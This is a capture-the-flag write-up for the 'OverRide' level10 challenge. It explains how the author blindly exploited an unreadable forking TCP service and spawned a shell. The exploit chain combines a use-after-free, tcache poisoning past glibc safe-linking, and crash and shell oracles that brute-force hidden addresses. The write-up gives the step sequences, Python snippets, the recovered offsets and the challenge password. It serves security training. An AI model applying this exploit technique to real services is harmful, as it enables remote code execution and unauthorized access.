# OverRide - level10 (wintermute) Walkthrough

> The finale: a **black-box forking TCP service** (`:4245`, runs as `flag10`, binary unreadable,
> no source). Solved **blind** by combining a heap **tcache-poisoning arbitrary write** with a
> forking-server **crash/shell oracle** to brute-force the two image offsets we can't read — the
> same philosophy as level00 (`bobby`), but on a heap target instead of a stack one.
> **Result (flag10 / final password): `0oqu3auabps2ya6e7kzocnj4q8p7igi9`**

---

## 0. The setup (and what makes it "blind")

```bash
Description=Override level10 (wintermute) TCP service on :4245
ExecStart=/opt/override/wintermute
$ ps -eo pid,user,cmd | grep wintermute
  796 flag10 /opt/override/wintermute
$ ls -l /opt/override/wintermute
-rwx------ 1 flag10 flag10 ... wintermute        # 0700 -> level10 cannot read it
```

No source, no readable binary, empty home. So the win path and all addresses must be found by
**interacting with the service**. Crucially it is a **forking server**: `fork()` clones the
parent's address space, so PIE base / heap / canary are randomised **once per service lifetime**
and are **identical across connections**. A crash only kills the child → we get an **unlimited
oracle** (ALIVE vs DEAD vs SHELL). This is exactly the lever level00 used.

---

## 1. Protocol & primitives (recovered black-box — see `recon.py`)

```
1)spawn 2)sever 3)inscribe 4)probe 5)merge 6)quit
```

Node = 48 bytes → `0x40` chunk: `[ fn-ptr (8) | data (40) ]`. Slots 0–15 (strict bounds).

| cmd | behaviour |
|---|---|
| spawn(slot) | `nodes[slot]=malloc(48)`; `node[0]=default_handler`; `node[8:48]=0` |
| sever(slot) | `free(nodes[slot])` **without clearing** → **use-after-free** |
| inscribe(slot,buf) | `read(fd, nodes[slot], n)` from **offset 0**, `n` **unbounded** |
| probe(slot) | `write(fd, nodes[slot], 48)` → **read/leak** (works on freed chunks) |
| **merge** | calls a **global** function pointer `G` (verified: *not* any node handler) |

### Two leaks (stable for the whole service lifetime)

```python
spawn(0); probe(0)[:8]   # node fn-ptr  = base + 0x1389    (a PIE code pointer, 0x55..)
sever(0); probe(0)[:8]   # tcache fd    = chunk >> 12       (heap page, safe-linking)
```

The fn-ptr is a **binary** pointer (`0x55..`, not libc `0x7f..`). glibc is 2.39 (safe-linking).

---

## 2. The win model

`merge` calls a global `G`. The intended win is a copy of level09:

```
tcache-poison -> allocate a node on &G -> inscribe G = win -> merge -> win() -> shell
```

To do it we need three **image-relative** numbers, none of which we can read from the binary:
`off_handler` (to turn the leak into a base), `&G`, and `win`. We recover all three **blind**.

### 2-1. Arbitrary write (tcache poisoning, glibc 2.39 safe-linking)

All nodes are `0x40` chunks (tcache bin 2). With the UAF `inscribe` we overwrite a freed chunk's
`fd`, so after two allocations `malloc` returns an address **we chose**:

```
spawn A, B ; sever A ; sever B           # tcache: B -> A   (count 2)
inscribe B.fd = (heap_page) ^ TARGET     # PROTECT_PTR(B, TARGET); B>>12 == heap_page
spawn -> B ; spawn -> TARGET             # TARGET must be 16-aligned (tcache check)
```

### 2-2. Finding `&G` — a merge **crash** oracle

For each candidate address `T` (16-aligned, scanning the `.bss` offset range), poison a node onto
`T`, then:

- `inscribe(T) = p64(handler)` (a valid pointer) → `merge` → **ALIVE**, and
- `inscribe(T) = p64(0x4141…)` (garbage)        → `merge` → **DEAD** (crash)

…happens **iff `T` is exactly `&G`** (only then do the 8 bytes we write *become* the pointer
`merge` calls). The hit:

```
[&G HIT] &G = 0x556288ed8040        # = handler + 0x2cb7
```

Because `&G = base + 0x4040` is the sibling-template BSS slot, this also **confirms**
`off_handler = 0x1389` and `base = handler − 0x1389` (= `0x556288ed4000`).

### 2-3. Finding `win` — a merge **shell** oracle (the heap "scanwin")

Now that we can write `&G`, brute-force `win` exactly like level00's `scanwin`, but the candidate
is the **value** written to `G` rather than a saved RIP:

```python
for off in range(0x1200, 0x1600):
    poison &G ; inscribe(&G) = p64(base + off) ; merge ; send "id"
    if b"uid=" in reply:  win = base + off      # SHELL
```

Hit:

```
[WIN] off_win = 0x14bd   win = 0x556288ed54bd
uid=1022(flag10) ...
```

(`bruteforce.py` runs phases 2-2/2-3; it must run **on the box** against `127.0.0.1:4245` for
speed, detached, writing results to the home dir — `/tmp` is per-session on this host.)

---

## 3. The final exploit (offsets now known)

```
OFF_HANDLER = 0x1389   OFF_G = 0x4040   OFF_WIN = 0x14bd

spawn(0); probe(0)      -> handler ; base = handler - 0x1389
sever(0); probe(0)      -> heap_page (A >> 12)
&G = base + 0x4040 ;  win = base + 0x14bd

sever(1)                                  # tcache: B -> A
inscribe(1, p64(heap_page ^ &G))          # poison B.fd -> &G
spawn(2); spawn(3)                         # spawn3 lands on &G
inscribe(3, p64(win))                      # G = win
merge()                                    # G() == win() == system("/bin/sh")
-> cat /home/flag10/.pass
```

Result:

```
[+] handler = 0x556288ed5389
[+] base    = 0x556288ed4000
[+] &G      = 0x556288ed8040
[+] win     = 0x556288ed54bd
uid=1022(flag10) gid=1024(flag10) groups=1024(flag10),1002(flaggroup)
FLAG10:
0oqu3auabps2ya6e7kzocnj4q8p7igi9
```

> If the service restarts, the base/heap/offsets-as-absolute-addresses change; re-run
> `bruteforce.py` once (it needs no image base — it rediscovers `&G` and `win` behaviourally).
> The *relative* offsets (`0x1389`, `0x4040`, `0x14bd`) are binary-invariant and can be reused.

---

## 4. One-line summary (for review)

```
black-box forking server -> fixed base + crash/shell ORACLE across connections
  leak: probe(node)      -> base + 0x1389 (code) ;  sever+probe -> heap >> 12
  write: tcache poison (safe-linking) -> malloc returns an address we pick
  find &G : merge CRASH oracle  (valid ptr -> ALIVE, garbage -> DEAD) => &G = base+0x4040
  find win: merge SHELL oracle  (write base+off to G, merge, test uid=) => win = base+0x14bd
  fire   : poison &G ; G = win ; merge -> win() -> system("/bin/sh") -> flag10
```

**Takeaways**
- **A forking server is a blind-exploitation goldmine**: fixed layout + a crash oracle = you can
  *brute-force addresses you cannot read*. This is the same engine as level00's stack `scanwin`,
  applied to a heap arbitrary-write + an indirect-call trigger.
- **Pick the right oracle per unknown**: a *crash* oracle pinpoints the writable target (`&G`); a
  *shell* oracle pinpoints the code target (`win`). Each reduces a 1-D search.
- **Lesson learned the hard way:** my first pass declared this "unsolvable without the binary" —
  wrong. I was anchored on *needing exact offsets up front* and missed that the forking oracle lets
  you **discover them behaviourally**. When a binary is unreadable but the service forks, reach for
  the oracle before concluding you're blocked.
